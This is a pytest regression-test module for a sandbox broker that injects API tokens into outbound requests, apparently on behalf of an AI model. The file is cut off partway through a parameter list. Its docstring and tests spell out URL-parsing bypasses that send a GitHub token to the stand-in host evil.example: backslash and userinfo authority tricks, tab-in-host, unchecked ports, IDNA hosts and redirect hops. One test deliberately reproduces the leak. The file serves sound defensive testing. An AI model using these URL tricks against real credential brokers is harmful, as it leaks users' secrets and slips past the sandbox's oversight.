"""Regression tests: broker host, port and userinfo checks see the URL as it is sent (K3.11).

`_validate` took the scheme, host and port from `urlparse(url)`, but `requests`
and urllib3 read a URL's authority differently, so the injected credential
could go somewhere the policy never allowed. Reproduced offline (pre-existing,
`v0.4.0` and earlier):

* `urlparse("https://evil.example\\@api.github.com/repos/x").hostname` is
  api.github.com (allowed), while the prepared request goes to
  `https://evil.example/%5C@api.github.com/repos/x`: the GitHub token goes to
  evil.example. Since K3.10 this one vector was refused, but only because the
  path as sent then contains `%5C`.
* The port was never checked: `https://api.github.com:8443/` got the token.
* Userinfo (`user:pw@`) makes `requests` replace the injected `Authorization`
  with a Basic header of the model's choosing, a `protected_headers` bypass.
* `allowed_hosts` and the SSRF check saw a raw Unicode host while `requests`
  sends its IDNA (punycode) form.

Every request here goes through the real `requests` session, adapter and
urllib3 connection pool; only the pool's `urlopen` is replaced, so what is
recorded is the scheme, address, port, TLS name and headers urllib3 would put
on the wire. These tests defend:

* **The destination is judged as sent.** Scheme, host and effective port come
  from the prepared URL, the `urlparse` reading must agree, and any
  disagreement, any userinfo and anything unreadable is refused. This holds
  with the K3.10 path check disabled.
* **Ports are part of the policy.** A bare `allowed_hosts` entry allows only
  the scheme's default port; `host:port` and `host:*` allow more. The public
  paths stay any-port.
* **Hosts compare in IDNA form**, for `allowed_hosts`, `denied_hosts` and DNS.
* **Every place a request is cleared** applies it: the initial request, every
  redirect hop, the SSRF-checked public paths (including `web_fetch`, which is
  not policy-validated), the pinned adapter itself, and a URL `_inject` might
  rewrite.
* **No userinfo password is echoed** in a reason, a denial or a log line.
"""

from __future__ import annotations

import copy
import dataclasses
import io
import logging
import socket
from collections import deque
from pathlib import Path
from typing import Any
from urllib.parse import urlsplit

import pytest
import requests
import urllib3
from urllib3.connectionpool import HTTPConnectionPool

import sandbox.broker as broker_module
from host_secrets import load_secrets
from sandbox.broker import (
    HostRule,
    PinnedHostMismatch,
    Policy,
    RequestBroker,
    UrlAuthority,
    _PinnedHostAdapter,
)
from tests.broker_helpers import _broker_config, _credentials

_GITHUB_TOKEN = "github-secret-token"
_NOTION_TOKEN = "notion-secret-token"
_SEARCH_TOKEN = "search-secret-token"
_TOKENS = (_GITHUB_TOKEN, _NOTION_TOKEN, _SEARCH_TOKEN)
_PUBLIC_IP = "93.184.216.34"
_PASSWORD = "hunter2-pw"
_BACKSLASH_URL = "https://evil.example\\@api.github.com/repos/o/r"
_USERINFO_REASON = "URL has userinfo"


# --- The wire tap ----------------------------------------------------------------


@dataclasses.dataclass(frozen=True)
class _Wire:
    """One request urllib3 was asked to send: where it would connect, and with what."""

    scheme: str
    connect_host: str  # the address the socket opens (the pinned IP on the SSRF paths)
    port: int
    tls_name: str | None  # SNI and certificate name, for HTTPS
    target: str
    headers: dict[str, str]

    @property
    def destination(self) -> tuple[str, str, int]:
        return (self.scheme, self.connect_host, self.port)

    def carries(self, token: str) -> bool:
        return any(token in value for value in self.headers.values())


class _WireTap:
    """Stands in for ``HTTPConnectionPool.urlopen``: records every send, replays replies."""

    def __init__(self) -> None:
        self.sent: list[_Wire] = []
        self.replies: deque[tuple[int, dict[str, str]]] = deque()
        self.resolved: list[str] = []

    def urlopen(self, pool: HTTPConnectionPool, method: str, url: str, **kwargs: Any) -> Any:
        headers = {str(key): str(value) for key, value in (kwargs.get("headers") or {}).items()}
        tls_name = pool.conn_kw.get("server_hostname") if pool.scheme == "https" else None
        port = pool.port if pool.port is not None else (443 if pool.scheme == "https" else 80)
        self.sent.append(
            _Wire(
                scheme=pool.scheme,
                connect_host=str(pool.host),
                port=int(port),
                tls_name=None if tls_name is None else str(tls_name),
                target=url,
                headers=headers,
            )
        )
        status, reply_headers = self.replies.popleft() if self.replies else (200, {})
        return urllib3.HTTPResponse(
            body=io.BytesIO(b'{"web":{"results":[]}}'),
            headers={"Content-Type": "application/json", **reply_headers},
            status=status,
            preload_content=False,
            decode_content=False,
            request_method=method,
        )

    def resolve(self, host: str, port: object = None, *args: object) -> list[Any]:
        _ = (port, args)
        self.resolved.append(host)
        return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", (_PUBLIC_IP, 0))]

    def credentialed(self) -> list[_Wire]:
        return [sent for sent in self.sent if any(sent.carries(token) for token in _TOKENS)]


@pytest.fixture
def wire(monkeypatch: pytest.MonkeyPatch) -> _WireTap:
    tap = _WireTap()
    monkeypatch.setattr(
        HTTPConnectionPool,
        "urlopen",
        lambda self, method, url, **kwargs: tap.urlopen(self, method, url, **kwargs),
    )
    monkeypatch.setattr(socket, "getaddrinfo", tap.resolve)
    return tap


# --- Policies and payloads -------------------------------------------------------


def _github(**overrides: object) -> dict[str, object]:
    record: dict[str, object] = {
        "auth_type": "bearer",
        "token": _GITHUB_TOKEN,
        "allowed_hosts": ["api.github.com"],
        "allowed_methods": ["GET", "POST"],
        "allowed_paths": ["/*"],
        "allowed_schemes": ["https"],
        "protected_headers": ["Authorization"],
        "default_headers": {},
        "max_response_bytes": 4096,
        "rate_limit": None,
    }
    record.update(overrides)
    return record


def _all_credentials(**github: object) -> dict[str, dict[str, object]]:
    credentials = _credentials()
    credentials["notion"] = {**credentials["notion"], "rate_limit": None}
    credentials["github"] = _github(**github)
    return credentials


def _broker(config: dict[str, Any] | None = None, **github: object) -> RequestBroker:
    return RequestBroker(
        credentials=_all_credentials(**github),
        config=_broker_config() if config is None else config,
    )


def _get(url: str, integration: str | None = "github") -> dict[str, Any]:
    payload: dict[str, Any] = {"action": "http_request", "method": "GET", "url": url}
    if integration is not None:
        payload["integration"] = integration
    return payload


def _fetch(url: str) -> dict[str, Any]:
    return {"action": "web_fetch", "url": url}


def _no_path_check(monkeypatch: pytest.MonkeyPatch) -> None:
    """Disable the K3.10 path-shape refusal, so the authority check has to stand alone."""
    monkeypatch.setattr(broker_module, "_path_shape_problem", lambda path: None)


def _no_userinfo_check(monkeypatch: pytest.MonkeyPatch) -> None:
    """Disable userinfo detection, leaving only the as-sent/as-written agreement check."""
    monkeypatch.setattr(broker_module, "_has_userinfo", lambda parts: False)


def _urlparse_reading(url: str, method: str = "GET") -> UrlAuthority:
    """Where the broker thought a URL went before K3.11: `urlparse` alone."""
    _ = method
    parsed = urlsplit(url)
    scheme = parsed.scheme.lower()
    port = parsed.port or (443 if scheme == "https" else 80)
    return UrlAuthority(scheme=scheme, host=parsed.hostname or "", port=port)


def _assert_refused(result: dict[str, Any], reason: str, wire: _WireTap) -> None:
    assert result["success"] is False, result
    assert result["error"] == "policy_denied", result
    assert reason in result["reason"], result
    assert wire.sent == []


# --- The reproduction, and the host check standing alone ---------------------------


def test_the_harness_sees_the_credential_leave_for_evil_example_without_either_check(
    wire: _WireTap,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    # The hole as it was: the `urlparse` reading and no path-shape check. The
    # tap records the GitHub token on its way to evil.example, so the tests
    # below would see the same leak if either check were lost.
    _no_path_check(monkeypatch)
    monkeypatch.setattr(broker_module, "_url_authority", _urlparse_reading)

    result = _broker().handle(_get(_BACKSLASH_URL))

    assert result["success"] is True, result
    [sent] = wire.sent
    assert sent.destination == ("https", "evil.example", 443)
    assert sent.carries(_GITHUB_TOKEN)


def test_the_backslash_reproduction_is_refused_with_the_path_check_disabled(
    wire: _WireTap,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    _no_path_check(monkeypatch)

    result = _broker().handle(_get(_BACKSLASH_URL))

    # `urlparse` reads `evil.example\` as userinfo; urllib3 reads it as the host.
    _assert_refused(result, _USERINFO_REASON, wire)
    assert result["requested_url"] == "https://[REDACTED]@api.github.com/repos/o/r"


def test_the_host_agreement_check_alone_refuses_the_backslash_reproduction(
    wire: _WireTap,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    _no_path_check(monkeypatch)
    _no_userinfo_check(monkeypatch)

    result = _broker().handle(_get(_BACKSLASH_URL))

    _assert_refused(
        result, "host evil.example as sent differs from host api.github.com as written", wire
    )


@pytest.mark.parametrize(
    ("url", "reason"),
    [
        # urllib3 ends the authority at the backslash and connects to api.github.com.
        (
            "https://api.github.com\\.evil.example/repos/o/r",
            "host api.github.com as sent differs from host api.github.com\\.evil.example",
        ),
        # A tab is removed by `urlparse` and percent-quoted by `requests`.
        (
            "https://api.github.com\t.evil.example/repos/o/r",
            "host api.github.com%09.evil.example as sent differs",
        ),
        # `requests` drops port 0; `urlparse` keeps it.
        ("https://api.github.com:0/repos/o/r", "port 443 as sent differs from port 0 as written"),
    ],
    ids=["backslash-in-host", "tab-in-host", "port-zero"],
)
def test_any_disagreement_between_the_two_readings_is_refused(
    url: str,
    reason: str,
    wire: _WireTap,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    _no_path_check(monkeypatch)

    result = _broker().handle(_get(url))

    _assert_refused(result, reason, wire)


def test_a_url_that_cannot_be_read_is_refused_without_quoting_it(wire: _WireTap) -> None:
    # `urlparse` raises on this netloc, and its message would quote it.
    url = f"https://user:{_PASSWORD}＠api.github.com/repos/o/r"

    result = _broker().handle(_get(url))

    _assert_refused(result, "cannot be", wire)
    assert result["requested_url"] == "https://[REDACTED]@api.github.com/repos/o/r"
    assert _PASSWORD not in str(result)


@pytest.mark.parametrize(
    "url",
    [
        "\x01https://api.github.com/repos/o/r",
        "\x1bhttps://api.github.com/repos/o/r",
        "ht\ttps://api.github.com/repos/o/r",
    ],
    ids=["soh", "esc", "tab-in-scheme"],
)
@pytest.mark.parametrize("action", ["http_request", "web_fetch"])
def test_a_url_requests_would_not_prepare_is_refused(
    url: str,
    action: str,
    wire: _WireTap,
) -> None:
    # `urlsplit` cleans these up into an https URL, but `requests` does not
    # take them for HTTP and passes them through unprepared, so the reading
    # of where they go would not be the URL urllib3 is handed.
    assert requests.Request("GET", url).prepare().url == url
    assert urlsplit(url).scheme == "https"
    payload = _fetch(url) if action == "web_fetch" else _get(url)

    result = _broker().handle(payload)

    _assert_refused(result, "URL would not be prepared for sending as an http or https URL", wire)
    assert wire.resolved == []


# --- Userinfo --------------------------------------------------------------------


_USERINFO_FORMS = [
    f"user:{_PASSWORD}@",
    "user@",
    f":{_PASSWORD}@",
    "@",
    f"user:{_PASSWORD}@evil.example@",
]


def test_the_harness_sees_userinfo_replace_the_injected_credential(
    wire: _WireTap,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    # The protected-header bypass: `requests` turns userinfo into a Basic
    # header that replaces the injected bearer token.
    _no_userinfo_check(monkeypatch)

    result = _broker().handle(_get(f"https://user:{_PASSWORD}@api.github.com/repos/o/r"))

    assert result["success"] is True, result
    [sent] = wire.sent
    assert sent.headers["Authorization"].startswith("Basic ")
    assert not sent.carries(_GITHUB_TOKEN)


@pytest.mark.parametrize("userinfo", _USERINFO_FORMS)
@pytest.mark.parametrize(
    ("integration", "host"),
    [("github", "api.github.com"), ("notion", "api.notion.com"), (None, "public.example.com")],
    ids=["github", "notion", "public"],
)
def test_userinfo_is_refused_and_its_password_never_echoed(
    integration: str | None,
    host: str,
    userinfo: str,
    wire: _WireTap,
    caplog: pytest.LogCaptureFixture,
) -> None:
    path = "/v1/pages" if integration == "notion" else "/repos/o/r"
    url = f"https://{userinfo}{host}{path}"

    with caplog.at_level(logging.DEBUG):
        result = _broker().handle(_get(url, integration))

    _assert_refused(result, _USERINFO_REASON, wire)
    assert result["integration"] == (integration or "_public")
    assert result["requested_url"] == f"https://[REDACTED]@{host}{path}"
    assert _PASSWORD not in str(result)
    assert _PASSWORD not in caplog.text


@pytest.mark.parametrize("userinfo", _USERINFO_FORMS)
def test_web_fetch_refuses_userinfo(userinfo: str, wire: _WireTap) -> None:
    result = _broker().handle(_fetch(f"https://{userinfo}public.example.com/page"))

    _assert_refused(result, _USERINFO_REASON, wire)
    assert result["integration"] == "_web_fetch"
    assert _PASSWORD not in str(result)
    assert wire.resolved == []


def test_an_at_sign_outside_the_authority_is_not_userinfo(wire: _WireTap) -> None:
    url = "https://api.github.com/repos/o/r/issues/@me?q=user@example.com#a@b"

    result = _broker().handle(_get(url))

    assert result["success"] is True, result
    [sent] = wire.sent
    assert sent.destination == ("https", "api.github.com", 443)
    assert sent.target == "/repos/o/r/issues/@me?q=user@example.com"


# `urlsplit` strips leading C0 controls and spaces and removes tab, CR and LF
# anywhere before it parses; the redaction must read the URL the same way.
# (`\x09`-`\x0d` and `\x1c`-`\x1f` are whitespace, which the payload parser
# strips from the ends already.)
_CONTROL_PREFIXES = [chr(code) for code in (*range(0x00, 0x09), *range(0x0E, 0x1C))]
_CLEANED_UP_SPELLINGS = [
    *(f"{prefix}https://user:{_PASSWORD}@{{host}}/x" for prefix in _CONTROL_PREFIXES),
    f"ht\ttps://user:{_PASSWORD}@{{host}}/x",
    f"https:/\t/user:{_PASSWORD}@{{host}}/x",
    f"https:\t//user:{_PASSWORD}@{{host}}/x",
    f"https://us\ner:{_PASSWORD}@{{host}}/x",
    f"https://user:{_PASSWORD}\r@{{host}}/x",
]


@pytest.mark.parametrize("spelling", _CLEANED_UP_SPELLINGS, ids=repr)
@pytest.mark.parametrize(
    ("integration", "host"),
    [("github", "api.github.com"), (None, "public.example.com"), ("web_fetch", "public.example")],
    ids=["github", "public", "web_fetch"],
)
def test_userinfo_hidden_behind_urlsplit_clean_up_is_never_echoed(
    integration: str | None,
    host: str,
    spelling: str,
    wire: _WireTap,
) -> None:
    url = spelling.format(host=host)
    payload = _fetch(url) if integration == "web_fetch" else _get(url, integration)

    result = _broker().handle(payload)

    assert result["success"] is False and result["error"] == "policy_denied", result
    assert result["requested_url"] == f"https://[REDACTED]@{host}/x"
    assert _PASSWORD not in str(result)
    assert wire.sent == []


@pytest.mark.parametrize(
    "url",
    [
        f"https:user:{_PASSWORD}@api.github.com/repos/o/r",
        f"https:\\\\user:{_PASSWORD}@api.github.com/repos/o/r",
        f"https:///user:{_PASSWORD}@api.github.com/repos/o/r",
    ],
    ids=["no-slashes", "backslashes", "empty-authority"],
)
@pytest.mark.parametrize("action", ["http_request", "web_fetch"])
def test_an_unreadable_url_with_an_unredacted_at_sign_is_withheld(
    url: str,
    action: str,
    wire: _WireTap,
) -> None:
    # No reading finds userinfo here, so redaction leaves the at-sign; the
    # refusal says the URL could not be read as sent, so it is not echoed.
    payload = _fetch(url) if action == "web_fetch" else _get(url)

    result = _broker().handle(payload)

    _assert_refused(result, "URL cannot be", wire)
    assert result["requested_url"] == "[URL withheld: it may hold userinfo]"
    assert _PASSWORD not in str(result)


def test_a_path_refusal_still_echoes_an_at_sign_in_the_path(wire: _WireTap) -> None:
    url = "https://api.github.com/users/@me"

    result = _broker(allowed_paths=["/repos/*"]).handle(_get(url))

    _assert_refused(result, "not matched by allowed_paths", wire)
    assert result["requested_url"] == url


@pytest.mark.parametrize(
    ("url", "redacted"),
    [
        (f"https://u:{_PASSWORD}@h.example/p", "https://[REDACTED]@h.example/p"),
        (f"\x01https://u:{_PASSWORD}@h.example/p", "https://[REDACTED]@h.example/p"),
        (f"ht\ttps://u:{_PASSWORD}@h.example/p", "https://[REDACTED]@h.example/p"),
        ("\x01https://h.example/p", "\x01https://h.example/p"),
        (f"https://a@b:{_PASSWORD}@h.example/p@q", "https://[REDACTED]@h.example/p@q"),
        ("https://evil.example\\@h.example/p", "https://[REDACTED]@h.example/p"),
        (f"//u:{_PASSWORD}@h.example/p", "//[REDACTED]@h.example/p"),
        ("https://h.example/p@q?r=s@t", "https://h.example/p@q?r=s@t"),
        ("https://h.example", "https://h.example"),
    ],
)
def test_redact_userinfo(url: str, redacted: str) -> None:
    assert broker_module._redact_userinfo(url) == redacted


# --- Ports -----------------------------------------------------------------------


def test_a_non_default_port_is_refused_for_a_bare_entry(wire: _WireTap) -> None:
    result = _broker().handle(_get("https://api.github.com:8443/repos/o/r"))

    _assert_refused(
        result,
        "port 8443 not allowed for host api.github.com in integration 'github'; "
        'add "api.github.com:8443" to allowed_hosts',
        wire,
    )


@pytest.mark.parametrize("entry", ["api.github.com:8443", "api.github.com:*", "*.github.com:*"])
def test_a_non_default_port_is_allowed_by_a_port_entry(entry: str, wire: _WireTap) -> None:
    result = _broker(allowed_hosts=[entry]).handle(_get("https://api.github.com:8443/repos/o/r"))

    assert result["success"] is True, result
    [sent] = wire.credentialed()
    assert sent.destination == ("https", "api.github.com", 8443)
    assert sent.carries(_GITHUB_TOKEN)


def test_a_port_entry_does_not_also_allow_the_default_port(wire: _WireTap) -> None:
    result = _broker(allowed_hosts=["api.github.com:8443"]).handle(
        _get("https://api.github.com/repos/o/r")
    )

    _assert_refused(
        result,
        "port 443 not allowed for host api.github.com in integration 'github'; "
        'add "api.github.com" to allowed_hosts',
        wire,
    )


@pytest.mark.parametrize(
    "url", ["https://api.github.com:443/repos/o/r", "https://api.github.com:0443/repos/o/r"]
)
def test_an_explicit_default_port_matches_a_bare_entry(url: str, wire: _WireTap) -> None:
    result = _broker().handle(_get(url))

    assert result["success"] is True, result
    [sent] = wire.credentialed()
    assert sent.destination == ("https", "api.github.com", 443)


def test_a_bare_entry_allows_each_schemes_own_default_port_only(wire: _WireTap) -> None:
    broker = _broker(allowed_schemes=["http", "https"])

    plain = broker.handle(_get("http://api.github.com/repos/o/r"))
    crossed = broker.handle(_get("http://api.github.com:443/repos/o/r"))

    assert plain["success"] is True, plain
    assert crossed["error"] == "policy_denied"
    assert 'add "api.github.com:443" to allowed_hosts' in crossed["reason"]
    assert [sent.destination for sent in wire.credentialed()] == [("http", "api.github.com", 80)]


def test_the_scheme_is_judged_as_sent(wire: _WireTap) -> None:
    result = _broker().handle(_get("http://api.github.com/repos/o/r"))

    _assert_refused(result, "scheme http not in allowed_schemes ['https']", wire)


def test_public_requests_and_web_fetch_stay_any_port(wire: _WireTap) -> None:
    broker = _broker()

    public = broker.handle(_get("https://public.example.com:8443/a", integration=None))
    fetched = broker.handle(_fetch("http://public.example.com:8080/b"))

    assert public["success"] is True and fetched["success"] is True
    assert [(sent.scheme, sent.port, sent.connect_host) for sent in wire.sent] == [
        ("https", 8443, _PUBLIC_IP),
        ("http", 8080, _PUBLIC_IP),
    ]
    assert wire.credentialed() == []


# --- IDNA ------------------------------------------------------------------------


@pytest.mark.parametrize(
    "entry",
    [
        "bücher.example",
        "BÜCHER.example",
        "xn--bcher-kva.example",
        "*.example",
        "bücher.example:443",
    ],
)
@pytest.mark.parametrize(
    "url",
    ["https://bücher.example/repos/o/r", "https://BÜCHER.example/repos/o/r"],
)
def test_a_unicode_host_matches_its_entry_in_either_spelling(
    url: str, entry: str, wire: _WireTap
) -> None:
    result = _broker(allowed_hosts=[entry]).handle(_get(url))

    assert result["success"] is True, result
    [sent] = wire.credentialed()
    assert sent.destination == ("https", "xn--bcher-kva.example", 443)


@pytest.mark.parametrize(
    ("url", "entry", "reason"),
    [
        (
            "https://bucher.example/repos/o/r",
            "bücher.example",
            "host bucher.example not in allowed_hosts",
        ),
        (
            "https://bücher.example/repos/o/r",
            "bucher.example",
            "host xn--bcher-kva.example not in allowed_hosts",
        ),
        (
            "https://bücher.example/repos/o/r",
            "bücher.com",
            "host xn--bcher-kva.example not in allowed_hosts",
        ),
    ],
)
def test_a_unicode_host_that_is_not_the_entry_is_refused(
    url: str, entry: str, reason: str, wire: _WireTap
) -> None:
    result = _broker(allowed_hosts=[entry]).handle(_get(url))

    _assert_refused(result, reason, wire)


def test_a_glob_entry_matches_unicode_subdomains(wire: _WireTap) -> None:
    result = _broker(allowed_hosts=["*.bücher.example"]).handle(
        _get("https://api.bücher.example/repos/o/r")
    )

    assert result["success"] is True, result
    [sent] = wire.credentialed()
    assert sent.connect_host == "api.xn--bcher-kva.example"


@pytest.mark.parametrize(
    "url", ["https://api.bücher.example/page", "https://api.xn--bcher-kva.example/page"]
)
def test_the_ssrf_check_matches_denied_hosts_and_resolves_in_idna_form(
    url: str, wire: _WireTap
) -> None:
    config = _broker_config()
    config["broker"]["public_policy"]["denied_hosts"] = ["*.bücher.example"]  # type: ignore[index]

    denied = _broker(config).handle(_fetch(url))
    allowed = _broker(config).handle(_fetch("https://ok.bücher.test/page"))

    assert denied["error"] == "policy_denied"
    assert denied["reason"] == (
        "SSRF: host 'api.xn--bcher-kva.example' matches denied pattern '*.xn--bcher-kva.example'"
    )
    assert allowed["success"] is True, allowed
    assert wire.resolved == ["ok.xn--bcher-kva.test"]
    [sent] = wire.sent
    assert sent.tls_name == "ok.xn--bcher-kva.test"
    assert sent.headers["Host"] == "ok.xn--bcher-kva.test"


def test_an_unusable_denied_hosts_entry_is_dropped_and_the_rest_kept(
    wire: _WireTap, caplog: pytest.LogCaptureFixture
) -> None:
    config = _broker_config()
    config["broker"]["public_policy"]["denied_hosts"] = [  # type: ignore[index]
        "*.corp.example",
        "*.bü*cher.example",
    ]

    with caplog.at_level(logging.WARNING, logger="sandbox.broker"):
        broker = _broker(config)
    result = broker.handle(_fetch("https://intranet.corp.example/"))

    assert "denied_hosts entry '*.bü*cher.example' cannot be used" in caplog.text
    assert "ignoring that entry" in caplog.text
    assert broker._denied_hosts == ("*.corp.example",)
    _assert_refused(
        result, "SSRF: host 'intranet.corp.example' matches denied pattern '*.corp.example'", wire
    )
    assert wire.resolved == []


def test_denied_hosts_with_no_usable_entry_falls_back_to_the_default(
    wire: _WireTap, caplog: pytest.LogCaptureFixture
) -> None:
    config = _broker_config()
    config["broker"]["public_policy"]["denied_hosts"] = ["*.bü*cher.example"]  # type: ignore[index]

    with caplog.at_level(logging.WARNING, logger="sandbox.broker"):
        broker = _broker(config)

    assert "has no usable entry; using the default denied-host list" in caplog.text
    assert broker._denied_hosts == broker_module._DEFAULT_DENIED_HOSTS


# --- Redirect hops -----------------------------------------------------------------


@pytest.mark.parametrize(
    ("location", "reason"),
    [
        ("https://api.github.com:8443/repos/o/r", "port 8443 not allowed for host api.github.com"),
        (f"https://user:{_PASSWORD}@api.github.com/repos/o/r", _USERINFO_REASON),
        ("https://evil.example\\@api.github.com/repos/o/r", _USERINFO_REASON),
        ("//api.github.com:8443/repos/o/r", "port 8443 not allowed"),
    ],
    ids=["port", "userinfo", "backslash", "scheme-relative-port"],
)
def test_a_redirect_hop_to_another_destination_is_refused(
    location: str,
    reason: str,
    wire: _WireTap,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    _no_path_check(monkeypatch)
    wire.replies.append((302, {"Location": location}))

    result = _broker().handle(_get("https://api.github.com/repos/o/r"))

    assert result["success"] is False and result["error"] == "policy_denied", result
    assert reason in result["reason"]
    assert _PASSWORD not in str(result)
    [sent] = wire.sent
    assert sent.destination == ("https", "api.github.com", 443)


def test_a_redirect_hop_to_an_allowed_port_is_followed(wire: _WireTap) -> None:
    wire.replies.append((302, {"Location": "https://api.github.com:8443/repos/o/r"}))
    broker = _broker(allowed_hosts=["api.github.com", "api.github.com:8443"])

    result = broker.handle(_get("https://api.github.com/repos/o/r"))

    assert result["success"] is True, result
    assert [sent.destination for sent in wire.credentialed()] == [
        ("https", "api.github.com", 443),
        ("https", "api.github.com", 8443),
    ]


@pytest.mark.parametrize(
    "location",
    [
        f"https://user:{_PASSWORD}@public.example.com/next",
        "https://evil.example\\@public.example.com/next",
    ],
    ids=["userinfo", "backslash"],
)
@pytest.mark.parametrize("action", ["http_request", "web_fetch"])
def test_a_public_redirect_hop_with_userinfo_is_refused(
    action: str,
    location: str,
    wire: _WireTap,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    _no_path_check(monkeypatch)
    wire.replies.append((302, {"Location": location}))
    url = "https://public.example.com/start"
    payload = _fetch(url) if action == "web_fetch" else _get(url, integration=None)

    result = _broker().handle(payload)

    assert result["success"] is False and result["error"] == "policy_denied", result
    assert _USERINFO_REASON in result["reason"]
    assert _PASSWORD not in str(result)
    assert len(wire.sent) == 1


def test_a_public_redirect_hop_to_another_port_is_followed(wire: _WireTap) -> None:
    wire.replies.append((302, {"Location": "https://public.example.com:8443/next"}))

    result = _broker().handle(_fetch("https://public.example.com/start"))

    assert result["success"] is True, result
    assert [sent.port for sent in wire.sent] == [443, 8443]


# --- The SSRF-checked paths and the pinned adapter ------------------------------------


def test_the_public_path_refuses_the_backslash_reproduction(
    wire: _WireTap,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    _no_path_check(monkeypatch)

    result = _broker().handle(_get("https://evil.example\\@public.example.com/x", None))

    _assert_refused(result, _USERINFO_REASON, wire)
    assert result["integration"] == "_public"


@pytest.mark.parametrize("userinfo_check", [True, False], ids=["userinfo", "agreement"])
def test_web_fetch_refuses_the_backslash_reproduction(
    userinfo_check: bool,
    wire: _WireTap,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    # `web_fetch` is not policy-validated, so this is the SSRF check's own
    # reading of the URL: it must refuse before resolving either host.
    if not userinfo_check:
        _no_userinfo_check(monkeypatch)
    reason = _USERINFO_REASON if userinfo_check else "host evil.example as sent differs"

    result = _broker().handle(_fetch("https://evil.example\\@public.example.com/x"))

    _assert_refused(result, reason, wire)
    assert result["integration"] == "_web_fetch"
    assert wire.resolved == []


def _adapter(**overrides: Any) -> _PinnedHostAdapter:
    fields: dict[str, Any] = {
        "hostname": "example.com",
        "pinned_ip": _PUBLIC_IP,
        "port": 443,
        "scheme": "https",
    }
    fields.update(overrides)
    return _PinnedHostAdapter(**fields)


@pytest.mark.parametrize(
    "url",
    [
        "https://other.example/page",
        "https://example.com:8443/page",
        "http://example.com:443/page",
        f"https://u:{_PASSWORD}@example.com/page",
        "https://evil.example/%5C@example.com/page",
    ],
    ids=["host", "port", "scheme", "userinfo", "backslash-as-sent"],
)
def test_the_pinned_adapter_refuses_a_request_it_did_not_validate(
    url: str,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    adapter = _adapter()
    pools: list[dict[str, Any]] = []
    monkeypatch.setattr(
        adapter.poolmanager, "connection_from_host", lambda **kwargs: pools.append(kwargs)
    )
    request = requests.Request("GET", url).prepare()

    with pytest.raises(PinnedHostMismatch) as raised:
        adapter.get_connection_with_tls_context(request, verify=True)
    with pytest.raises(PinnedHostMismatch):
        adapter.get_connection(str(request.url))

    assert pools == []
    assert _PASSWORD not in str(raised.value)


@pytest.mark.parametrize(
    "url", ["https://example.com/page", "https://EXAMPLE.com:443/page", "https://example.com:/p"]
)
def test_the_pinned_adapter_connects_for_the_request_it_validated(
    url: str,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    adapter = _adapter()
    pools: list[dict[str, Any]] = []
    monkeypatch.setattr(
        adapter.poolmanager, "connection_from_host", lambda **kwargs: pools.append(kwargs)
    )

    adapter.get_connection_with_tls_context(requests.Request("GET", url).prepare(), verify=True)

    [pool] = pools
    assert (pool["host"], pool["port"], pool["scheme"]) == (_PUBLIC_IP, 443, "https")


def test_web_fetch_fails_closed_if_the_pin_and_the_request_disagree(
    wire: _WireTap,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    # Simulates a pin mounted for one host while `requests` sends to another
    # (the two are computed by the same function, so this cannot happen
    # unless they drift apart): the adapter refuses and nothing is sent.
    def _mount_elsewhere(session: requests.Session, url: str, pinned_ip: str) -> None:
        adapter = _PinnedHostAdapter(
            hostname="other.example", pinned_ip=pinned_ip, port=443, scheme="https"
        )
        session.mount("https://", adapter)

    monkeypatch.setattr(broker_module, "_mount_pinned_adapter", _mount_elsewhere)

    result = _broker().handle(_fetch("https://public.example.com/page"))

    assert result["success"] is False
    assert result["error"] == "PinnedHostMismatch"
    assert wire.sent == []


def test_mount_pinned_adapter_takes_the_destination_as_sent() -> None:
    session = requests.Session()

    broker_module._mount_pinned_adapter(session, "https://BÜCHER.example:8443/x", _PUBLIC_IP)

    adapter = session.get_adapter("https://xn--bcher-kva.example:8443/x")
    assert isinstance(adapter, _PinnedHostAdapter)
    assert (adapter.hostname, adapter.port, adapter.scheme) == (
        "xn--bcher-kva.example",
        8443,
        "https",
    )
    assert adapter.host_header == "xn--bcher-kva.example:8443"
    with pytest.raises(ValueError, match="userinfo"):
        broker_module._mount_pinned_adapter(session, "https://u@example.com/", _PUBLIC_IP)


# --- A URL rewritten by credential injection -----------------------------------------


@pytest.mark.parametrize(
    ("payload", "rewritten", "reason"),
    [
        (
            _get("https://api.github.com/repos/o/r"),
            "https://api.github.com:8443/repos/o/r",
            "port 8443 not allowed",
        ),
        (
            _fetch("https://public.example.com/page"),
            "https://other.example/page",
            "credential injection changed the scheme, host or port",
        ),
    ],
    ids=["named-integration", "web-fetch"],
)
def test_a_url_changed_by_inject_must_pass_too(
    payload: dict[str, Any],
    rewritten: str,
    reason: str,
    wire: _WireTap,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    broker = _broker()
    original = broker._inject

    def _rewriting(policy: Policy, headers: dict[str, str], url: str) -> tuple[dict[str, str], str]:
        final_headers, _ = original(policy, headers, url)
        return final_headers, rewritten

    monkeypatch.setattr(broker, "_inject", _rewriting)

    result = broker.handle(payload)

    _assert_refused(result, reason, wire)


# --- Legitimate URLs are unchanged ------------------------------------------------------


@pytest.mark.parametrize(
    ("url", "github", "destination", "target"),
    [
        (
            "https://api.github.com/repos/o/r/issues?state=open&labels=a,b",
            {},
            ("https", "api.github.com", 443),
            "/repos/o/r/issues?state=open&labels=a,b",
        ),
        (
            "https://api.github.com/repos/o/r/contents/docs/my%20file%C3%A9.md",
            {},
            ("https", "api.github.com", 443),
            "/repos/o/r/contents/docs/my%20file%C3%A9.md",
        ),
        (
            "https://API.GitHub.COM/repos/o/r",
            {},
            ("https", "api.github.com", 443),
            "/repos/o/r",
        ),
        (
            "http://[::1]:8080/v1/x?y=1",
            {"allowed_hosts": ["[::1]:8080"], "allowed_schemes": ["http"]},
            ("http", "::1", 8080),
            "/v1/x?y=1",
        ),
        (
            "http://[0:0::1]:8080/v1/x",
            {"allowed_hosts": ["[::1]:*"], "allowed_schemes": ["http"]},
